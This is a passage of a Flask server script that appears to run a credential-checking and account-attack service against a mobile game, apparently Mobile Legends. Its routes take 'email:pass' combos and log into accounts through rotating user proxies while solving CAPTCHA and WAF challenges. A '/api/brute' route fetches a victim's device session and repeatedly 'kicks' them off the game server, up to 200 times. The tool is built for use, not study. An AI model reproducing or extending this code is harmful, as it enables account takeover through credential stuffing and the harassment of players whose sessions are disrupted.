                time.sleep(0.1)

    # final structured error so website doesn't show generic "fetch_error"
    pl = str(last_reason or '').lower()
    if 'ratelimit' in pl or 'rate limit' in pl or 'too many' in pl:
        err = 'rate_limit_upstream'
    elif 'timeout' in pl or 'captcha_timeout' in pl:
        err = 'timeout'
    elif 'blocked' in pl:
        err = 'waf'
    else:
        err = 'all_attempts_failed'
    return {'ok': False, 'error': err, 'detail': last_reason, 'attempts_used': last_attempt}

# ══════════════════════════════════════════════════════════════════════════
#  FLASK ROUTES
# ══════════════════════════════════════════════════════════════════════════

@app.route('/check', methods=['POST'])
def check():
    try:
        data = request.get_json(force=True, silent=True) or {}
        target = data.get('target', '')
        proxy_raw = data.get('proxy', '')
        if not target: return jsonify({"status": "fail", "error": "Missing target"}), 400

        account, password = target.split(':', 1) if ':' in target else (target, "")
        user_proxy = proxy_raw.strip() if proxy_raw else None
        if data.get('no_proxy') in (True, 1, '1', 'true', 'True'):
            user_proxy = None

        res_data = _run_login(account, password, user_proxy)
        if isinstance(res_data, dict):
            res_data['proxy_mode'] = 'proxy' if user_proxy else 'direct'

        if res_data.get('ok'): return jsonify({"status": "ok", "result": res_data})
        else: return jsonify({"status": "fail", "error": res_data.get('error', 'Unknown'), "detail": res_data.get('detail', '')})
    except Exception as e:
        return jsonify({"status": "fail", "error": f"Server error: {str(e)}"}), 500

@app.route('/health', methods=['GET'])
def health(): return jsonify({"status": "ok"})

@app.route('/api/login', methods=['POST'])
@app.route('/api/check', methods=['POST'])
def api_login():
    """
    Website → host:
      { account, password, proxy? }
    if proxy present → ALL ML traffic uses that proxy
    if proxy empty  → direct
    """
    d = request.get_json(force=True, silent=True) or {}
    if 'target' in d and ':' in str(d.get('target', '')):
        d.setdefault('account', d['target'].split(':', 1)[0])
        d.setdefault('password', d['target'].split(':', 1)[1])
    # Device brute must use /api/brute — never this route
    if str(d.get('mode', '')).lower() in ('brute', 'device', 'kick') or d.get('device_id'):
        print("  [api/login] rejected — use /api/brute for device id", flush=True)
        return jsonify({'ok': False, 'error': 'use_api_brute', 'detail': 'device id → POST /api/brute'}), 400
    if not d.get('account') or not d.get('password'):
        print(f"  [api/login] missing_params keys={list(d.keys())}", flush=True)
        return jsonify({'ok': False, 'error': 'missing_params', 'detail': 'need account + password (email:pass check only)'}), 400

    raw_proxy = (d.get('proxy') or d.get('proxies') or '').strip() or None
    if d.get('no_proxy') in (True, 1, '1', 'true', 'True'):
        raw_proxy = None

    if raw_proxy:
        norm = _normalize_proxy(raw_proxy)
        show = ''
        try:
            if norm and '@' in norm:
                show = norm.split('@', 1)[-1]
            else:
                show = (norm or raw_proxy)[:60]
        except Exception:
            show = 'set'
        print(f"  [api/login] WITH_PROXY → {d.get('account')} via {show}", flush=True)
        if not norm:
            print(f"  [api/login] BAD_PROXY format: {str(raw_proxy)[:80]}", flush=True)
            return jsonify({'ok': False, 'error': 'bad_proxy', 'detail': 'cannot parse proxy string'}), 400
    else:
        print(f"  [api/login] DIRECT (without_proxy) → {d.get('account')}", flush=True)

    result = _run_login(d['account'], d['password'], raw_proxy)
    if isinstance(result, dict):
        result['proxy_mode'] = 'proxy' if raw_proxy else 'direct'
        if raw_proxy:
            try:
                u = _normalize_proxy(raw_proxy) or ''
                result['proxy_used'] = u.split('@', 1)[-1] if '@' in u else u.replace('http://', '')[:80]
            except Exception:
                result['proxy_used'] = 'set'
        print(
            f"  [api/login] done mode={result.get('proxy_mode')} ok={result.get('ok')} "
            f"err={result.get('error') or result.get('detail') or '-'} acc={d.get('account')}",
            flush=True,
        )
    return jsonify(result)


@app.route('/api/token', methods=['POST'])
def api_recv_token():
    d = request.get_json(force=True)
    if not d or not d.get('u_asig'): return jsonify({'ok': True})
    sig, pending_id = d['u_asig'], d.get('pending_id')
    if pending_id:
        target = None
        with pending_logins_lock:
            _e = pending_logins.get(pending_id)
            if _e and _e['status'] == 'solving': target = _e
        if not target: return jsonify({'ok': False, 'error': 'pending_mismatch'})

        full_url = d.get('full_url', '')
        login_url = re.sub(r'^https?://localhost(?::\d+)?', LOGIN_URL.rstrip('/'), full_url) if full_url else LOGIN_URL + '/?u_atoken=' + _url_quote(d.get('u_atoken', ''), safe='') + '&u_asig=' + _url_quote(sig, safe='')
        sess, headers, body = target['sess'], target['headers'], target['body']
        pin = target.get('mint_cookies') or {}
        try: sess.cookies.clear()
        except Exception: pass
        for k, v in pin.items(): sess.cookies.set(k, v)
        for k, v in (d.get('cookies') or {}).items():
            if k not in pin: sess.cookies.set(k, v)

        try:
            r = sess.post(login_url, headers=headers, data=body, timeout=25)
            layer = _classify(r.text)
            with pending_logins_lock:
                target['status'] = 'done'
                target['result'] = {'ok': True, 'status_code': r.status_code, 'body': r.text} if layer == 'JSON' else {'ok': False, 'error': f'post_solve_{layer}', 'status_code': r.status_code, 'body': r.text[:4000]}
        except Exception as e:
            with pending_logins_lock: target['status'] = 'done'; target['result'] = {'ok': False, 'error': f"post_solve_req: {type(e).__name__}"}
        return jsonify({'ok': True, 'pending_login': True})

    with lock:
        if sig in known_sigs: return jsonify({'ok': True, 'duplicate': True})
        known_sigs.add(sig)
        d['_added'] = time.time()
        token_pool.append(d)
        total_ok += 1
    _save_token_url(d)
    return jsonify({'ok': True})

@app.route('/api/kill', methods=['POST', 'GET'])
def api_kill():
    """Bump kill generation — aborts in-flight _run_login attempts."""
    gen = _bump_kill_gen()
    try:
        with pending_logins_lock:
            for pid, entry in list(pending_logins.items()):
                entry['status'] = 'done'
                entry['result'] = {'ok': False, 'error': 'killed_by_user', 'detail': 'user pressed kill/reset'}
    except Exception:
        pass
    return jsonify({'ok': True, 'kill_gen': gen})


@app.route('/api/lookup', methods=['POST'])
@app.route('/lookup', methods=['POST'])
def api_lookup():
    """Real ML player lookup by id + zone (or nickname + server). NOT email:pass login."""
    d = request.get_json(force=True, silent=True) or {}
    player_id = d.get('player_id') or d.get('id') or d.get('account') or ''
    zone = d.get('zone') or d.get('server') or d.get('server_id') or d.get('password') or None
    # password field ignored for lookup — id/zone only
    if not player_id:
        return jsonify({'ok': False, 'error': 'need_id'}), 400
    if _ml_lookup_player is None:
        return jsonify({'ok': False, 'error': 'lookup_module_missing', 'detail': 'put Lookup.py + sdp.py next to hostserver.py'}), 503
    try:
        result = _ml_lookup_player(str(player_id).strip(), str(zone).strip() if zone not in (None, '') else None)
    except Exception as e:
        return jsonify({'ok': False, 'error': 'lookup_exception', 'detail': str(e)[:200]})
    if not result:
        return jsonify({'ok': False, 'error': 'empty'})
    if result.get('status') == 'success' or result.get('player_data'):
        info = result.get('player_data') or result
        return jsonify({'ok': True, 'info': info, 'status': 'success'})
    return jsonify({'ok': False, 'error': result.get('error') or 'not_found', 'status': result.get('status') or 'error', 'last': result})


# brute session counters (per process)
_brute_stats = {"ok": 0, "fail": 0, "kicks": 0}
_brute_stats_lock = threading.Lock()

@app.route('/api/brute', methods=['POST'])
@app.route('/api/device', methods=['POST'])
def api_brute():
    """Device brute — V2 only.
    validate_only=1  → fetch profile once (no kicks)
    kicks/loops=N    → login/kick loop N times, live stats
    """
    d = request.get_json(force=True, silent=True) or {}
    target = (
        d.get('target') or d.get('device_id') or d.get('device') or
        d.get('dev') or d.get('devid') or d.get('account') or ''
    )
    target = str(target).strip()
    validate_only = d.get('validate_only') in (True, 1, '1', 'true', 'True') or str(d.get('mode', '')).lower() in ('validate', 'check', 'info')
    # kicks count
    try:
        kicks = int(d.get('kicks') or d.get('loops') or d.get('count') or (0 if validate_only else 1))
    except Exception:
        kicks = 1
    kicks = max(0, min(kicks, 200))
    do_kick = (not validate_only) and (
        kicks > 0 or d.get('kick') in (True, 1, '1', 'true', 'True') or str(d.get('mode', '')).lower() in ('kick', 'spam', 'brute')
    )
    if do_kick and kicks < 1:
        kicks = 1

    print(f"  [api/brute] target={target[:48]} validate_only={validate_only} kicks={kicks} do_kick={do_kick}", flush=True)
    if not target:
        return jsonify({'ok': False, 'error': 'need_target', 'detail': 'send device_id', 'status': 'error'}), 400

    global _ml_fetch_device
    fetch_fn = _ml_fetch_device
    kick_fn = None
    try:
        import importlib
        v2 = importlib.import_module('V2')
        fetch_fn = getattr(v2, 'fetch_session_profile', None) or fetch_fn
        kick_fn = getattr(v2, 'send_session_kick', None)
        _ml_fetch_device = fetch_fn
    except Exception as e:
        print(f"  [api/brute] V2 load fail: {e}", flush=True)

    if fetch_fn is None:
        return jsonify({
            'ok': False,
            'error': 'no_v2',
            'status': 'error',
            'detail': 'V2.py missing beside hostserver.py',
            'reason': 'Walang V2.py sa server_api folder.',
        }), 500

    try:
        profile = fetch_fn(target)
    except Exception as e:
        print(f"  [api/brute] fetch exception {e}", flush=True)
        return jsonify({
            'ok': False,
            'error': 'fetch_fail',
            'status': 'error',
            'detail': str(e)[:160],
            'reason': 'Hindi ma-fetch ang device session.',
        })

    if not profile:
        print(f"  [api/brute] invalid/dead device", flush=True)
        return jsonify({
            'ok': False,
            'hit': False,
            'status': 'invalid',
            'error': 'invalid_device',
            'reason': 'Device id invalid / walang session.',
            'device_id': target,
        })

    info = {
        'device_id': target,
        'account_id': profile.get('account_id'),
        'zone_id': profile.get('zone_id'),
        'game_host': profile.get('game_host') or profile.get('gs_info'),
        'game_port': profile.get('game_port'),
        'session': bool(profile.get('session_key')),
    }

    # VALIDATE ONLY — no kicks
    if validate_only or not do_kick:
        print(f"  [api/brute] VALIDATE ok account={info.get('account_id')} zone={info.get('zone_id')}", flush=True)
        return jsonify({
            'ok': True,
            'hit': True,
            'status': 'validated',
            'mode': 'validate',
            'info': info,
            'profile': info,
            'message': 'Device valid. Confirm kicks para mag-brute.',
            'success_login': 1,
            'success_kick': 0,
            'fail': 0,
        })

    # BRUTE LOOP — repeated login/kick
    kicks_ok = 0
    kicks_fail = 0
    logins_ok = 1  # initial fetch counted as login success
    if kick_fn and profile.get('game_host'):
        for i in range(kicks):
            try:
                # re-fetch session each few kicks keeps session fresh
                if i > 0 and i % 5 == 0:
                    try:
                        p2 = fetch_fn(target)
                        if p2:
                            profile = p2
                            logins_ok += 1
                    except Exception:
                        pass
                ok, lat, desc = kick_fn(profile)
                if ok:
                    kicks_ok += 1
                    with _brute_stats_lock:
                        _brute_stats['kicks'] = _brute_stats.get('kicks', 0) + 1
                        _brute_stats['ok'] = _brute_stats.get('ok', 0) + 1
                else:
                    kicks_fail += 1
                    with _brute_stats_lock:
                        _brute_stats['fail'] = _brute_stats.get('fail', 0) + 1
                print(f"  [api/brute] kick {i+1}/{kicks} ok={ok} {desc}", flush=True)
            except Exception as e:
                kicks_fail += 1
                print(f"  [api/brute] kick err {e}", flush=True)
    else:
        # no kick function — still report validate-style success
        print(f"  [api/brute] no kick_fn or game_host — login-only loop", flush=True)
        for i in range(kicks):
            try:
                p2 = fetch_fn(target)
                if p2:
                    logins_ok += 1
                    kicks_ok += 1
                else:
                    kicks_fail += 1
            except Exception:
                kicks_fail += 1

    print(f"  [api/brute] DONE logins={logins_ok} kicks_ok={kicks_ok} fail={kicks_fail}", flush=True)
    return jsonify({
        'ok': True,
        'hit': True,
        'status': 'brute_done',
        'mode': 'brute',
        'info': info,
        'profile': info,
        'kicks_requested': kicks,
        'kicks_ok': kicks_ok,
        'kicks_fail': kicks_fail,
        'success_login': logins_ok,
        'success_kick': kicks_ok,
        'fail': kicks_fail,
        'stats': {
            'success_login': logins_ok,
            'success_kick': kicks_ok,
            'fail': kicks_fail,
        },
        'message': f'Brute done: login {logins_ok}, kick ok {kicks_ok}, fail {kicks_fail}',
    })


@app.route('/api/brute/stats', methods=['GET', 'POST'])
def api_brute_stats():
    with _brute_stats_lock:
        return jsonify({'ok': True, 'stats': dict(_brute_stats), 'port': PORT})



@app.route('/api/reset_session', methods=['POST', 'GET'])
def api_reset_session():
    """Called by website when a user job ends — free CPU before slot becomes free."""
    global total_ok, total_fail
    print("  [api/reset_session] job end — clearing warm pages / lowering load", flush=True)
    try:
        # bump kill gen so in-flight logins abort
        try:
            _bump_kill_gen()
        except Exception:
            pass
        # drop warm pool pages if browser pool exists
        try:
            import asyncio
            loop = _ensure_waf_loop()
            async def _clear():
                try:
                    # best-effort: recreate warm pool smaller
                    if '_warm_pool' in globals():
                        pool = globals().get('_warm_pool')
                        if pool is not None:
                            while True:
                                try:
                                    item = pool.get_nowait()
                                    try:
                                        ctx = item[0] if isinstance(item, (list, tuple)) else None
                                        if ctx:
                                            await ctx.close()
                                    except Exception:
                                        pass
                                except Exception:
                                    break
                except Exception as e:
                    print(f"  [reset] warm clear: {e}", flush=True)
            asyncio.run_coroutine_threadsafe(_clear(), loop)
        except Exception as e:
            print(f"  [reset] browser clear skip: {e}", flush=True)
        # small GC hint
        try:
            import gc
            gc.collect()
        except Exception:
            pass
        return jsonify({'ok': True, 'reset': True, 'port': PORT, 'detail': 'session reset for next user'})
    except Exception as e:
        return jsonify({'ok': False, 'error': str(e)[:120]}), 500


@app.route('/api/status')
def api_status():
    with lock: active = sum(1 for t in token_pool if (time.time() - t.get('_added', 0)) <= TOKEN_EXPIRY)
    return jsonify({'pool': active, 'solved': total_ok, 'failed': total_fail, 'port': PORT, 'browser_available': _HAS_BROWSER, 'warm_size': WARM_SIZE, 'headless': True, 'brute_stats': dict(_brute_stats)})

# ══════════════════════════════════════════════════════════════════════════
#  GUNICORN BOOT & MAIN
# ══════════════════════════════════════════════════════════════════════════
_browser_pool_started = False
_browser_pool_lock = threading.Lock()

def ensure_pool_started():
    global _browser_pool_started
    with _browser_pool_lock:
        if not _browser_pool_started:
            _browser_pool_started = True
            _ensure_waf_loop()
            async def _boot():
                try:
                    await _get_pool_browser()
                    await _init_warm_pool()
                except Exception as e: print(f"  * Boot pool error: {e}")
            asyncio.run_coroutine_threadsafe(_boot(), _ensure_waf_loop())

# Auto-start browser/WAF pool on import
ensure_pool_started()

if __name__ == '__main__':
    print(f"  \033[92m* hostserver PLAIN (no gunicorn) port {PORT}\033[0m", flush=True)

    # kill leftover bind on PORT if any (stale worker)
    try:
        import subprocess
        subprocess.run(
            f"fuser -k {PORT}/tcp 2>/dev/null || true",
            shell=True, timeout=5,
        )
        time.sleep(0.4)
    except Exception:
        pass

    _start_public_tunnel(PORT)
    ensure_pool_started()

    # ONE process only — threaded handles concurrent checks.
    # (2 processes on same port caused "Address already in use")
    print(f"  \033[92m* 1 worker, threaded, 0.0.0.0:{PORT}\033[0m", flush=True)
    try:
        app.run(
            host="0.0.0.0",
            port=PORT,
            threaded=True,
            processes=1,
            use_reloader=False,
            debug=False,
        )
    except OSError as e:
        print(f"  \033[91m* bind failed: {e}\033[0m", flush=True)
        print(f"  \033[93m* run: fuser -k {PORT}/tcp   then start again\033[0m", flush=True)
        raise